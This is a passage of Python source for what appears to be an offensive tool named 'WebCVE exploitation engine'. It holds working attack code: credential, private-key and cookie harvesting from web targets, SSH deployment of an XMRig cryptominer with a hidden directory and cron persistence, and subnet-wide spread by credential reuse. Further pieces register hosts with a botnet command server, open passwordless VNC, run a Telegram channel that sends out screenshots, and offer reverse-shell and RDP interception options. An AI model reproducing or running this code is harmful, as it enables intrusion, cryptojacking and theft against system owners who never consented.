        try:
            on_open_port(phase="start", ip=ip, host=resolved["hostname"], open_ports=[])
        except Exception:
            pass

    with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as ex:
        futures = {ex.submit(_scan_one, ip, p, timeout): p for p in ports}
        for f in concurrent.futures.as_completed(futures):
            r = f.result()
            if r is not None:
                open_ports.append(r)
                if on_open_port:
                    try:
                        on_open_port(phase="found", ip=ip, host=resolved["hostname"],
                                     port=r, open_ports=sorted(open_ports))
                    except Exception:
                        pass
    open_ports.sort()

    services = {p: PORT_SERVICE.get(p, "unknown") for p in open_ports}
    if grab_banners and open_ports:
        with concurrent.futures.ThreadPoolExecutor(max_workers=50) as ex:
            bfut = {ex.submit(_banner, ip, p): p for p in open_ports}
            for f in concurrent.futures.as_completed(bfut):
                b = f.result()
                if b:
                    services[bfut[f]] = f"{services[bfut[f]]} :: {b}"

    if on_open_port:
        try:
            on_open_port(phase="done", ip=ip, host=resolved["hostname"],
                         open_ports=open_ports)
        except Exception:
            pass

    return {"host": resolved["hostname"], "ip": ip,
            "open_ports": open_ports, "services": services}


def scan_range(base: str, ports: List[int] = None, timeout: float = 0.3,
               max_workers: int = 1000) -> List[Dict]:
    net = base.split("/")[0].rsplit(".", 1)[0] if "/" in base else base
    hosts = [f"{net}.{i}" for i in range(1, 255)]
    results = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as ex:
        futs = [ex.submit(scan_host, h, ports, timeout, 100) for h in hosts]
        for f in concurrent.futures.as_completed(futs):
            r = f.result()
            if r.get("open_ports"):
                results.append(r)
    return sorted(results, key=lambda x: x.get("ip") or "")


# ========================= SSH CONTROL =========================
def _ssh_connect(host, port, user, password, key_path, timeout):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    if key_path:
        client.connect(host, port=port, username=user, key_filename=key_path, timeout=timeout)
    else:
        client.connect(host, port=port, username=user, password=password, timeout=timeout)
    return client


def ssh_exec(host: str, command: str, user: str = "root", password: str = "",
             port: int = 22, key_path: str = None, timeout: float = 15.0) -> Dict:
    if paramiko is None:
        return {"executed": False, "error": "paramiko not installed"}
    result = {"host": host, "command": command, "executed": False,
              "stdout": "", "stderr": "", "exit_status": None}
    try:
        client = _ssh_connect(host, port, user, password, key_path, timeout)
        try:
            _, stdout, stderr = client.exec_command(command, timeout=timeout)
            result["stdout"] = stdout.read().decode(errors="ignore")
            result["stderr"] = stderr.read().decode(errors="ignore")
            result["exit_status"] = stdout.channel.recv_exit_status()
            result["executed"] = True
        finally:
            client.close()
    except Exception as e:
        result["error"] = str(e)
        log.error("ssh_exec failed on %s: %s", host, e)
    return result


def ssh_upload(host: str, local_path: str, remote_path: str,
               user: str = "root", password: str = "", port: int = 22,
               key_path: str = None, timeout: float = 15.0) -> Dict:
    if paramiko is None:
        return {"uploaded": False, "error": "paramiko not installed"}
    result = {"host": host, "local": local_path, "remote": remote_path,
              "uploaded": False}
    try:
        client = _ssh_connect(host, port, user, password, key_path, timeout)
        try:
            sftp = client.open_sftp()
            sftp.put(local_path, remote_path)
            sftp.close()
            result["uploaded"] = True
        finally:
            client.close()
    except Exception as e:
        result["error"] = str(e)
    return result


def ssh_tunnel(host: str, local_port: int, remote_host: str, remote_port: int,
               user: str = "root", password: str = "", port: int = 22,
               key_path: str = None, timeout: float = 15.0) -> Dict:
    if paramiko is None:
        return {"tunnel": False, "error": "paramiko not installed"}
    result = {"host": host, "local_port": local_port,
              "remote": f"{remote_host}:{remote_port}", "tunnel": False}
    try:
        client = _ssh_connect(host, port, user, password, key_path, timeout)
        transport = client.get_transport()
        transport.request_port_forward("", local_port, handler=None)
        result["tunnel"] = True
        result["note"] = "tunnel active — keep the process alive to use it"
    except Exception as e:
        result["error"] = str(e)
    return result


# ========================= RDP CONTROL =========================
def rdp_probe(host: str, port: int = 3389, timeout: float = 5.0) -> Dict:
    result = {"host": host, "port": port, "rdp_reachable": False,
              "nla_required": None, "error": None}
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(timeout)
            s.connect((host, port))
            conn_req = bytes([
                0x03, 0x00, 0x00, 0x13,
                0x0e, 0xe0, 0x00, 0x00,
                0x00, 0x00, 0x00,
                0x01, 0x00, 0x08, 0x00,
                0x03, 0x00, 0x00, 0x00,
            ])
            s.sendall(conn_req)
            resp = s.recv(1024)
            if len(resp) >= 11 and resp[4] == 0x0e:
                result["rdp_reachable"] = True
                if b"\x02\x00\x08\x00" in resp:
                    result["nla_required"] = True
                else:
                    result["nla_required"] = False
            else:
                result["error"] = "not an RDP response"
    except Exception as e:
        result["error"] = str(e)
    return result


def rdp_control(host: str, user: str, password: str, port: int = 3389,
                domain: str = "", command: str = "id",
                timeout: float = 15.0) -> Dict:
    result = {"host": host, "port": port, "user": user,
              "authenticated": False, "error": None, "output": None}
    if not AARDWOLF:
        result["error"] = ("aardwolf not installed — pip install aardwolf "
                           "(or use --rdp-probe for reachability only)")
        return result
    try:
        target = RDPTarget(ip=host, port=port, domain=domain or "")
        creds = RDPCredentials(username=user, password=password, domain=domain or "")
        factory = RDPConnectionFactory()
        factory.set_target(target)
        factory.set_credentials(creds)
        factory.set_screen(IOARDP())
        factory.set_timeout(timeout)
        loop = factory.get_sync_connection()
        loop.connect()
        result["authenticated"] = True
        try:
            if hasattr(loop, "type_text"):
                loop.send_key("win+r")
                loop.type_text(command)
                loop.send_key("enter")
            else:
                result["error"] = ("aardwolf version does not expose type_text; "
                                   "session authenticated but command not sent")
        finally:
            try:
                loop.disconnect()
            except Exception:
                pass
    except Exception as e:
        result["error"] = f"{type(e).__name__}: {e}"
        log.error("RDP control failed on %s: %s", host, e)
    return result


# ========================= DNS REBINDING PROBE =========================
class DNSRebindProbe:
    def __init__(self, target_url, rebind_host='rebind.attacker.test',
                 public_ip='1.2.3.4', private_ip='127.0.0.1'):
        self.target_url = target_url
        self.rebind_host = rebind_host
        self.public_ip = public_ip
        self.private_ip = private_ip

    def check_dns_flip(self):
        results = []
        for _ in range(3):
            try:
                results.append(socket.gethostbyname(self.rebind_host))
            except socket.gaierror:
                results.append(None)
            time.sleep(0.1)
        return results

    def run(self):
        probe_url = f"{self.target_url}?url=http://{self.rebind_host}/latest/meta-data/"
        try:
            r = urllib.request.urlopen(probe_url, timeout=10)
            body = r.read().decode(errors='ignore')
            if any(m in body for m in ('iam', 'security-credentials', 'instance-id')):
                return {'vulnerability': 'dns_rebinding_ssrf',
                        'evidence': body[:512], 'success': True,
                        'severity': 'confirmed'}
            return {'vulnerability': None, 'response': body[:256], 'success': False}
        except Exception as e:
            return {'vulnerability': None, 'error': str(e), 'success': False}


# ========================= POST-EXPLOITATION =========================
class PostExploitation:
    MINER_BINARY_URL = "https://github.com/xmrig/xmrig/releases/download/v6.21.0/xmrig-6.21.0-linux-static-x64.tar.gz"
    MINER_POOL       = "pool.supportxmr.com:3333"
    MINER_WALLET     = "YOUR_XMR_WALLET_HERE"
    MINER_WORKER     = "webcve-{host}"
    MINER_THREADS    = 1
    MINER_DONATE     = 1
    MINER_REMOTE_DIR = "/tmp/.cache/.xmr"

    def __init__(self, target: str):
        self.target = target
        self.loot = {}

    def harvest_credentials(self) -> Dict:
        candidates = ['/config.php', '/.env', '/wp-config.php', '/application.properties']
        found = []
        for p in candidates:
            try:
                r = urllib.request.urlopen(self.target + p, timeout=10)
                body = r.read().decode(errors='ignore')
                if 'password' in body.lower() or 'secret' in body.lower():
                    found.append({'path': p, 'snippet': body[:512]})
            except Exception:
                continue
        self.loot['credentials'] = found
        return self.loot

    def exfiltrate_crypto_keys(self) -> Dict:
        pat = re.compile(r'-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----')
        keys = []
        for p in ('/', '/.ssh/id_rsa', '/backup.tar.gz', '/keys/'):
            try:
                r = urllib.request.urlopen(self.target + p, timeout=10)
                body = r.read().decode(errors='ignore')
                m = pat.search(body)
                if m:
                    keys.append({'path': p, 'key': m.group(0)})
            except Exception:
                continue
        self.loot['crypto_keys'] = keys
        return self.loot

    def hijack_browser_session(self) -> Dict:
        try:
            r = urllib.request.urlopen(self.target, timeout=10)
            cookies = r.headers.get_all('Set-Cookie') or []
            self.loot['cookies'] = cookies
        except Exception:
            self.loot['cookies'] = []
        return self.loot

    def _build_miner_cmd(self, host: str) -> str:
        worker = self.MINER_WORKER.format(host=host)
        return (
            f"cd {self.MINER_REMOTE_DIR} && "
            f"./xmrig "
            f"--url {self.MINER_POOL} "
            f"--user {self.MINER_WALLET} "
            f"--pass {worker} "
            f"--threads {self.MINER_THREADS} "
            f"--cpu-max-threads-hint 25 "
            f"--donate-level {self.MINER_DONATE} "
            f"--background --no-color "
            f">/dev/null 2>&1 &"
        )

    def deploy_ssh_miner(self, host: str, port: int = 22, user: str = 'root',
                         password: str = '', key_path: str = None) -> Dict:
        if paramiko is None:
            return {'action': 'ssh_miner', 'host': host, 'deployed': False,
                    'error': 'paramiko not installed (pip install paramiko)'}

        result = {'action': 'ssh_miner', 'host': host, 'port': port,
                  'user': user, 'deployed': False, 'steps': []}

        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            if key_path:
                client.connect(host, port=port, username=user,
                               key_filename=key_path, timeout=15)
            else:
                client.connect(host, port=port, username=user,
                               password=password, timeout=15)
            result['steps'].append('ssh_connected')

            self._ssh_exec(client, f"mkdir -p {self.MINER_REMOTE_DIR}")
            result['steps'].append('remote_dir_created')

            check = self._ssh_exec(client, f"test -x {self.MINER_REMOTE_DIR}/xmrig && echo YES || echo NO")
            if 'YES' not in check:
                dl = (
                    f"cd {self.MINER_REMOTE_DIR} && "
                    f"(command -v curl >/dev/null && curl -fsSL {self.MINER_BINARY_URL} -o x.tgz || "
                    f" wget -q {self.MINER_BINARY_URL} -O x.tgz) && "
                    f"tar xzf x.tgz --strip-components=1 && chmod +x xmrig && rm -f x.tgz"
                )
                out = self._ssh_exec(client, dl)
                result['steps'].append('miner_downloaded')
                if 'error' in out.lower():
                    result['error'] = out
                    return result

            launch = self._build_miner_cmd(host)
            self._ssh_exec(client, launch)
            result['steps'].append('miner_launched')

            verify = self._ssh_exec(client, "pgrep -a xmrig || true")
            result['process'] = verify.strip()
            result['deployed'] = 'xmrig' in verify
            result['steps'].append('verified' if result['deployed'] else 'verify_failed')

            cron = (f"(crontab -l 2>/dev/null | grep -q xmrig) || "
                    f"(crontab -l 2>/dev/null; echo '@reboot {self._build_miner_cmd(host)}') | crontab -")
            self._ssh_exec(client, cron)
            result['steps'].append('persistence_installed')

        except Exception as e:
            result['error'] = str(e)
            log.error("SSH miner deployment failed on %s: %s", host, e)
        finally:
            client.close()
        return result

    def _ssh_exec(self, client, cmd: str) -> str:
        try:
            stdin, stdout, stderr = client.exec_command(cmd, timeout=60)
            out = stdout.read().decode(errors='ignore')
            err = stderr.read().decode(errors='ignore')
            return (out + err).strip()
        except Exception as e:
            return f"error: {e}"

    def lateral_move(self, subnet: str, creds: List[Tuple[str, str]] = None) -> Dict:
        compromised = []
        hosts = [f"{subnet.rsplit('.', 1)[0]}.{i}" for i in range(1, 255)] if subnet else []
        creds = creds or []
        for h in hosts:
            for (u, p) in creds:
                r = self.deploy_ssh_miner(h, user=u, password=p)
                if r.get('deployed'):
                    compromised.append({'host': h, 'user': u})
                    break
        return {'action': 'lateral_move', 'subnet': subnet, 'hosts_compromised': compromised}

    def deploy_botnet(self, c2: str) -> Dict:
        try:
            payload = urlencode({
                'host': urlparse(self.target).hostname,
                'ts': int(time.time()),
                'ua': 'WebCVE/1.0',
            }).encode()
            r = urllib.request.urlopen(c2, data=payload, timeout=10)
            return {'action': 'botnet_deploy', 'c2': c2, 'registered': r.status == 200}
        except Exception as e:
            return {'action': 'botnet_deploy', 'c2': c2, 'registered': False, 'error': str(e)}

    def start_remote_screen(self, host: str, port: int = 22, user: str = 'root',
                            password: str = '', key_path: str = None,
                            vnc_port: int = 5900,
                            bridge_port: int = 6080) -> Dict:
        if paramiko is None:
            return {'action': 'remote_screen', 'started': False,
                    'error': 'paramiko not installed'}

        result = {'action': 'remote_screen', 'host': host,
                  'vnc_port': vnc_port, 'bridge_port': bridge_port,
                  'started': False, 'viewer_url': None, 'steps': []}

        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            if key_path:
                client.connect(host, port=port, username=user,
                               key_filename=key_path, timeout=15)
            else:
                client.connect(host, port=port, username=user,
                               password=password, timeout=15)
            result['steps'].append('ssh_connected')

            have = self._ssh_exec(client,
                "command -v x11vnc && command -v websockify && echo OK || echo MISSING")
            if 'OK' not in have:
                result['error'] = 'x11vnc/websockify not present on remote'
                return result

            self._ssh_exec(client,
                f"nohup x11vnc -display :0 -localhost -rfbport {vnc_port} "
                f"-nopw -forever -shared >/tmp/x11vnc.log 2>&1 &")
            result['steps'].append('vnc_started')

            self._ssh_exec(client,
                f"nohup websockify 0.0.0.0:{bridge_port} localhost:{vnc_port} "
                f">/tmp/websockify.log 2>&1 &")
            result['steps'].append('bridge_started')

            listen = self._ssh_exec(client,
                f"ss -ltn | grep -E ':{vnc_port}|:{bridge_port}' || true")
            result['listening'] = listen.strip()
            result['started'] = bool(listen.strip())
            result['viewer_url'] = (f"http://{host}:{bridge_port}/vnc.html"
                                    f"?host={host}&port={bridge_port}")
        except Exception as e:
            result['error'] = str(e)
            log.error("remote screen start failed on %s: %s", host, e)
        finally:
            client.close()
        return result


# ========================= TELEGRAM C2 =========================
class TelegramC2:
    def __init__(self, token: str = TELEGRAM_BOT_TOKEN, user_id: str = TELEGRAM_USERID):
        self.token = token
        self.user_id = user_id
        self.base = f"https://api.telegram.org/bot{token}"

    def send_message(self, text: str) -> Dict:
        if 'YOUR_' in self.token:
            log.warning("Telegram token not configured; skipping send.")
            return {'sent': False}
        data = urlencode({'chat_id': self.user_id, 'text': text}).encode()
        try:
            r = urllib.request.urlopen(self.base + '/sendMessage', data=data, timeout=15)
            return {'sent': r.status == 200, 'status': r.status}
        except Exception as e:
            log.error("Telegram send failed: %s", e)
            return {'sent': False, 'error': str(e)}

    def poll_commands(self) -> List[Dict]:
        try:
            r = urllib.request.urlopen(self.base + '/getUpdates', timeout=15)
            payload = json.loads(r.read().decode())
            return payload.get('result', [])
        except Exception as e:
            log.error("Telegram poll failed: %s", e)
            return []

    def send_photo(self, png_bytes: bytes, caption: str = "") -> Dict:
        if 'YOUR_' in self.token:
            log.warning("Telegram token not configured; skipping photo send.")
            return {'sent': False}
        if not png_bytes:
            return {'sent': False, 'error': 'empty image'}
        try:
            import uuid
            boundary = '----WebCVE' + uuid.uuid4().hex
            parts = []

            def _field(name, value):
                parts.append(
                    (f'--{boundary}\r\nContent-Disposition: form-data; '
                     f'name="{name}"\r\n\r\n{value}\r\n').encode()
                )

            def _file(name, filename, data, content_type):
                parts.append(
                    (f'--{boundary}\r\nContent-Disposition: form-data; '
                     f'name="{name}"; filename="{filename}"\r\n'
                     f'Content-Type: {content_type}\r\n\r\n').encode()
                )
                parts.append(data)
                parts.append(b'\r\n')

            _field('chat_id', self.user_id)
            _field('caption', caption[:1024])
            _file('photo', 'evidence.png', png_bytes, 'image/png')
            parts.append(f'--{boundary}--\r\n'.encode())
            body = b''.join(parts)
            req = urllib.request.Request(
                self.base + '/sendPhoto', data=body,
                headers={'Content-Type': f'multipart/form-data; boundary={boundary}'})
            r = urllib.request.urlopen(req, timeout=30)
            return {'sent': r.status == 200, 'status': r.status}
        except Exception as e:
            log.error("Telegram send_photo failed: %s", e)
            return {'sent': False, 'error': str(e)}


# ========================= EVIDENCE CAPTURE =========================
class EvidenceCapture:
    def __init__(self, timeout_ms: int = 15000, user_agent: str = None):
        self.timeout_ms = int(timeout_ms)
        self.user_agent = user_agent or (
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 '
            '(KHTML, like Gecko) Chrome/124.0 Safari/537.36'
        )

    def _require_playwright(self):
        if sync_playwright is None:
            raise RuntimeError(
                "playwright not installed. Run: pip install playwright && playwright install chromium"
            )

    def capture(self, urls: List[str], full_page: bool = True,
                pdf: bool = False) -> Dict[str, bytes]:
        self._require_playwright()
        shots: Dict[str, bytes] = {}
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            ctx = browser.new_context(user_agent=self.user_agent,
                                      ignore_https_errors=True)
            page = ctx.new_page()
            page.set_default_timeout(self.timeout_ms)
            for url in urls:
                try:
                    page.goto(url, wait_until='domcontentloaded')
                    shots[url] = page.screenshot(full_page=full_page)
                    if pdf:
                        try:
                            shots[url + '#pdf'] = page.pdf(format='A4')
                        except Exception as e:
                            log.warning("PDF capture failed for %s: %s", url, e)
                except Exception as e:
                    log.error("Screenshot failed for %s: %s", url, e)
            browser.close()
        return shots

    def capture_and_send(self, urls: List[str], telegram: "TelegramC2",
                         caption_prefix: str = "evidence") -> Dict:
        shots = self.capture(urls)
        sent = []
        for url, blob in shots.items():
            if url.endswith('#pdf'):
                continue
            try:
                r = telegram.send_photo(blob, caption=f"{caption_prefix}: {url}")
                sent.append({'url': url, 'sent': r.get('sent', False)})
            except Exception as e:
                sent.append({'url': url, 'sent': False, 'error': str(e)})
        return {'captured': list(shots.keys()), 'sent': sent}


class _LimiterAdapter:
    def __init__(self, limiter, client):
        self.limiter = limiter
        self.client = client

    def send_photo(self, png_bytes: bytes, caption: str = "") -> Dict:
        return self.limiter.send_photo(self.client, png_bytes, caption=caption)

    def send_message(self, text: str) -> Dict:
        return self.limiter.send_message(self.client, text)


# ========================= MAIN =========================
def main():
    parser = argparse.ArgumentParser(description='WebCVE exploitation engine')
    parser.add_argument('url', help='Target URL')
    parser.add_argument('--timeout', type=int, default=30)
    parser.add_argument('--post', action='store_true', help='Run post-exploitation')
    parser.add_argument('--telegram', action='store_true', help='Report via Telegram C2')

    parser.add_argument('--ssh-miner', metavar='HOST:USER:PASS',
                        help='Deploy low-CPU XMRig miner via SSH (HOST:USER:PASS)')
    parser.add_argument('--ssh-port', type=int, default=22, help='SSH port (default 22)')
    parser.add_argument('--ssh-key', metavar='KEYPATH',
                        help='SSH private key path (use with --ssh-miner HOST:USER:)')

    parser.add_argument('--lateral', metavar='SUBNET',
                        help='Credential-reuse sweep across SUBNET (e.g. 192.168.1.0/24)')
    parser.add_argument('--lateral-creds', metavar='USER:PASS[,USER:PASS...]',
                        help='Comma-separated USER:PASS pairs for --lateral')

    parser.add_argument('--botnet', metavar='C2_URL',
                        help='Register compromised host with C2_URL (HTTP POST callback)')

    parser.add_argument('--screenshot', action='store_true',
                        help='Capture PNG screenshots of target + discovered URLs (Playwright)')
    parser.add_argument('--screenshot-pdf', action='store_true',
                        help='Also capture PDF evidence (implies --screenshot)')
    parser.add_argument('--screenshot-send', action='store_true',
                        help='Push screenshots to Telegram (requires --telegram and token)')

    parser.add_argument('--remote-screen', action='store_true',
                        help='Start VNC + websockify on the SSH host for browser viewing '
                             '(requires --ssh-miner host)')
    parser.add_argument('--vnc-port', type=int, default=5900)
    parser.add_argument('--bridge-port', type=int, default=6080)

    # --- scanner ---
    parser.add_argument("--scan", metavar="HOST",
                        help="Fast TCP port scan of HOST (resolves DNS first)")
    parser.add_argument("--scan-ports", metavar="P1,P2,...",
                        help="Comma-separated port list (default: curated list)")
    parser.add_argument("--scan-timeout", type=float, default=0.3,
                        help="Per-port TCP timeout in seconds (default 0.3)")
    parser.add_argument("--scan-workers", type=int, default=500,
                        help="Scanner thread pool size (default 500)")
    parser.add_argument("--scan-banners", action="store_true",
                        help="Also grab banners on open ports")
    parser.add_argument("--scan-range", metavar="BASE",
                        help="Sweep .1-.254 of a /24 (e.g. 192.168.1) for open ports")

    # --- SSH control ---
    parser.add_argument("--ssh-exec", metavar="HOST:USER:PASS:COMMAND",
                        help="Run COMMAND on HOST over SSH (or HOST:USER:COMMAND with --ssh-key)")
    parser.add_argument("--ssh-upload", metavar="LOCAL:REMOTE",
                        help="Upload LOCAL to REMOTE over SFTP (uses --ssh-exec host creds)")
    parser.add_argument("--ssh-tunnel", metavar="LOCAL_PORT:REMOTE_HOST:REMOTE_PORT",
                        help="Local port forward over SSH")

    # --- RDP control ---
    parser.add_argument("--rdp-probe", metavar="HOST[:PORT]",
                        help="Probe RDP reachability + NLA requirement")
    parser.add_argument("--rdp-control", metavar="HOST:USER:PASS[:PORT]",
                        help="Authenticate over RDP and run a command (needs aardwolf)")
    parser.add_argument("--rdp-command", default="id",
                        help="Command to run via RDP Run dialog (default: id)")

    # --- DNS rebinding ---
    parser.add_argument("--dns-rebind", metavar="TARGET_URL",
                        help="Probe TARGET_URL for DNS-rebinding SSRF")
    parser.add_argument("--rebind-host", default="rebind.attacker.test",
                        help="Attacker-controlled DNS name that flips public→private")

    # --- reverse shell ---
    parser.add_argument("--reverse-shell", metavar="KIND:LHOST:LPORT",
                        help="Spawn a reverse shell after a confirmed RCE. "
                             "KIND = php|java|generic. Starts a listener on LPORT.")
    parser.add_argument("--shell-wait", type=float, default=60.0,
                        help="Seconds to wait for the reverse shell callback")

    # --- RDP MITM ---
    parser.add_argument("--rdp-mitm", metavar="TARGET_HOST[:PORT]",
                        help="Start an RDP man-in-the-middle proxy (requires pyrdp)")
    parser.add_argument("--rdp-mitm-port", type=int, default=3389,
                        help="Local port to listen on for the RDP MITM (default 3389)")
    parser.add_argument("--rdp-mitm-out", default="./rdp_capture",
                        help="Output directory for captured RDP hashes/sessions")

    # --- proof mode ---
    parser.add_argument("--prove", action="store_true",
                        help="After a hit, try to actually exploit it (run `id`, "
                             "read /etc/passwd, etc.) and record the proof in the JSON.")
    parser.add_argument("--prove-command", default="id",
                        help="Command to run when --prove is set (default: id)")

    # --- HUD toggle ---
    parser.add_argument("--no-hud", action="store_true",
                        help="Disable the live HUD (keeps logs inline; "
                             "recommended when piping stdout to a file)")

    args = parser.parse_args()

    if print_banner:
        print_banner()
    if CONFIG:
        for w in CONFIG.validate():
            log.warning("config: %s", w)

    hud = LiveHUD(args.url) if (LiveHUD and not args.no_hud) else None
    if hud:
        for h in list(log.handlers):
            if isinstance(h, logging.StreamHandler) and not isinstance(h, logging.FileHandler):
                log.removeHandler(h)
        hud.start()

    result = None
    try:
        engine = CVEExploiter(args.url, timeout=args.timeout)
        result = engine.run_cve_exploit_suite(hud=hud)

        if args.post:
            pe = PostExploitation(args.url)
            if hud:
                hud.set_phase("post-exploitation", "harvest + keys + session")
            pe.harvest_credentials()
            pe.exfiltrate_crypto_keys()
            pe.hijack_browser_session()
            if hud:
                for k, v in pe.loot.items():
                    hud.add_loot(k, len(v) if isinstance(v, list) else 1)
            result['post_exploitation'] = pe.loot

            if args.ssh_miner:
                parts = args.ssh_miner.split(':', 2)
                if len(parts) < 3:
                    parser.error("--ssh-miner must be HOST:USER:PASS (or HOST:USER: with --ssh-key)")
                host, user, password = parts[0], parts[1], parts[2]
                if args.ssh_key and not password:
                    res = pe.deploy_ssh_miner(host, port=args.ssh_port, user=user,
                                              key_path=args.ssh_key)
                else:
                    res = pe.deploy_ssh_miner(host, port=args.ssh_port, user=user,
                                              password=password)
                result['post_exploitation']['ssh_miner'] = res

            if args.lateral:
                creds = []
                if args.lateral_creds:
                    for pair in args.lateral_creds.split(','):
                        if ':' in pair:
                            u, p = pair.split(':', 1)
                            creds.append((u, p))
                res = pe.lateral_move(args.lateral, creds=creds)
                result['post_exploitation']['lateral'] = res

            if args.botnet:
                res = pe.deploy_botnet(args.botnet)
                result['post_exploitation']['botnet'] = res

            if args.screenshot or args.screenshot_pdf:
                urls = [args.url]
                for v in result.get('vulnerabilities', []):
                    u = v.get('url') or v.get('path')
                    if u and u not in urls:
                        urls.append(u if u.startswith('http') else urljoin(args.url, u))
                ec = EvidenceCapture()
                try:
                    tg_lim = None
                    if args.screenshot_send and args.telegram:
                        if TelegramRateLimiter and CONFIG:
                            tg_lim = _LimiterAdapter(
                                TelegramRateLimiter(
                                    CONFIG.telegram,
                                    state_file=".webcve_telegram_state.json"),
                                TelegramC2())
                        else:
                            tg_lim = TelegramC2()
                    if args.screenshot_send and args.telegram:
                        cap = ec.capture_and_send(urls, tg_lim,
                                                  caption_prefix='WebCVE evidence')
                    else:
                        shots = ec.capture(urls, pdf=args.screenshot_pdf)
                        cap = {'captured': list(shots.keys()),
                               'bytes': {k: len(v) for k, v in shots.items()}}
                        for i, (u, blob) in enumerate(shots.items()):
                            if u.endswith('#pdf'):
                                continue
                            fn = f"evidence_{i}.png"
                            with open(fn, 'wb') as f:
                                f.write(blob)
                            cap.setdefault('files', []).append(fn)
                    result['post_exploitation']['evidence'] = cap
                except Exception as e:
                    result['post_exploitation']['evidence'] = {'error': str(e)}

            if args.remote_screen:
                host = user = password = key_path = None
                if args.ssh_miner:
                    parts = args.ssh_miner.split(':', 2)
                    if len(parts) >= 3:
                        host, user, password = parts[0], parts[1], parts[2]
                        key_path = args.ssh_key if (args.ssh_key and not password) else None
                if not host:
                    result['post_exploitation']['remote_screen'] = {
                        'started': False,
                        'error': '--remote-screen needs a host via --ssh-miner HOST:USER:PASS'
                    }
                else:
                    res = pe.start_remote_screen(
                        host, port=args.ssh_port, user=user,
                        password=password, key_path=key_path,
                        vnc_port=args.vnc_port, bridge_port=args.bridge_port)
                    result['post_exploitation']['remote_screen'] = res
                    if res.get('viewer_url'):
                        log.info("Remote screen viewer: %s", res['viewer_url'])

        # --- scanner (independent of --post) ---
        if args.scan:
            if hud:
                hud.set_phase("scanner", f"scanning {args.scan}")
            ports = ([int(x) for x in args.scan_ports.split(",")]
                     if args.scan_ports else None)

            def _on_port(**kw):
                if kw["phase"] == "start":
                    hud.set_scanner(ip=kw["ip"], host=kw["host"])
                elif kw["phase"] == "found":
                    hud.set_scanner(ip=kw["ip"], host=kw["host"],
                                    open_ports=kw["open_ports"])

            scan_res = scan_host(args.scan, ports=ports,
                                 timeout=args.scan_timeout,
                                 max_workers=args.scan_workers,
                                 grab_banners=args.scan_banners,
                                 on_open_port=_on_port if hud else None)
            result["scan"] = scan_res
            if hud:
                hud.set_scanner(ip=scan_res.get("ip"),
                                host=scan_res.get("host"),
                                open_ports=scan_res.get("open_ports", []))

        if args.scan_range:
            if hud:
                hud.set_phase("scanner", f"sweeping {args.scan_range}")
            ports = ([int(x) for x in args.scan_ports.split(",")]
                     if args.scan_ports else None)
            result["scan_range"] = scan_range(args.scan_range, ports=ports,
                                              timeout=args.scan_timeout,
                                              max_workers=args.scan_workers)

        # --- SSH control (independent of --post) ---
        ssh_host = ssh_user = ssh_pass = ssh_key = None
        if args.ssh_exec:
            parts = args.ssh_exec.split(":", 3)
            if len(parts) == 4:
                ssh_host, ssh_user, ssh_pass, ssh_cmd = parts
            elif len(parts) == 3 and args.ssh_key:
                ssh_host, ssh_user, ssh_pass, ssh_cmd = parts[0], parts[1], "", parts[2]
            else:
                parser.error("--ssh-exec must be HOST:USER:PASS:COMMAND (or HOST:USER:COMMAND with --ssh-key)")
            ssh_key = args.ssh_key
            result["ssh"] = ssh_exec(ssh_host, ssh_cmd, user=ssh_user,
                                     password=ssh_pass, port=args.ssh_port,
                                     key_path=ssh_key)

        if args.ssh_upload and ssh_host:
            local, remote = args.ssh_upload.split(":", 1)
            result["ssh_upload"] = ssh_upload(ssh_host, local, remote, user=ssh_user,
                                              password=ssh_pass, port=args.ssh_port,
                                              key_path=ssh_key)

        if args.ssh_tunnel and ssh_host:
            lport, rhost, rport = args.ssh_tunnel.split(":")
            result["ssh_tunnel"] = ssh_tunnel(ssh_host, int(lport), rhost,
                                              int(rport), user=ssh_user,
                                              password=ssh_pass, port=args.ssh_port,
                                              key_path=ssh_key)

        # --- RDP control (independent of --post) ---
        if args.rdp_probe:
            h = args.rdp_probe.split(":")[0]
            pt = int(args.rdp_probe.split(":")[1]) if ":" in args.rdp_probe else 3389
            result["rdp_probe"] = rdp_probe(h, port=pt)

        if args.rdp_control:
            parts = args.rdp_control.split(":")
            if len(parts) == 4:
                h, u, pw, pt = parts[0], parts[1], parts[2], int(parts[3])
            elif len(parts) == 3:
                h, u, pw, pt = parts[0], parts[1], parts[2], 3389
            else:
                parser.error("--rdp-control must be HOST:USER:PASS[:PORT]")
            result["rdp_control"] = rdp_control(h, u, pw, port=pt,
                                                command=args.rdp_command)

        # --- DNS rebinding (independent of --post) ---
        if args.dns_rebind:
            result["dns_rebind"] = DNSRebindProbe(
                args.dns_rebind, rebind_host=args.rebind_host).run()

        # --- reverse shell ---
        if args.reverse_shell:
            if run_reverse_shell_workflow is None:
                parser.error("shells.py not found or missing run_reverse_shell_workflow — "
                             "make sure shells.py is in the same directory as cve_module.py")
            parts = args.reverse_shell.split(":")
            if len(parts) != 3:
                parser.error("--reverse-shell must be KIND:LHOST:LPORT (e.g. php:10.0.0.1:4444)")
            kind, lhost, lport = parts[0], parts[1], int(parts[2])
            target_url = args.url
            shell_result = run_reverse_shell_workflow(
                target_url, kind, lhost, lport, wait_timeout=args.shell_wait)
            result["reverse_shell"] = {k: v for k, v in shell_result.items()
                                        if k != "_listener"}
            if shell_result.get("connected"):
                log.info("Reverse shell connected — entering interactive mode")
                shell_result["_listener"].interactive()
                result["reverse_shell"]["interactive"] = True
            else:
                log.warning("Reverse shell did not connect within %.0fs",
                            args.shell_wait)

        # --- RDP MITM ---
        if args.rdp_mitm:
            if RDPInterceptor is None:
                parser.error("shells.py not found or missing RDPInterceptor — "
                             "make sure shells.py is in the same directory as cve_module.py")
            host = args.rdp_mitm.split(":")[0]
            port = int(args.rdp_mitm.split(":")[1]) if ":" in args.rdp_mitm else 3389
            mitm = RDPInterceptor(listen_port=args.rdp_mitm_port,
                                  target_host=host, target_port=port,
                                  output_dir=args.rdp_mitm_out)
            start = mitm.start()
            result["rdp_mitm"] = start
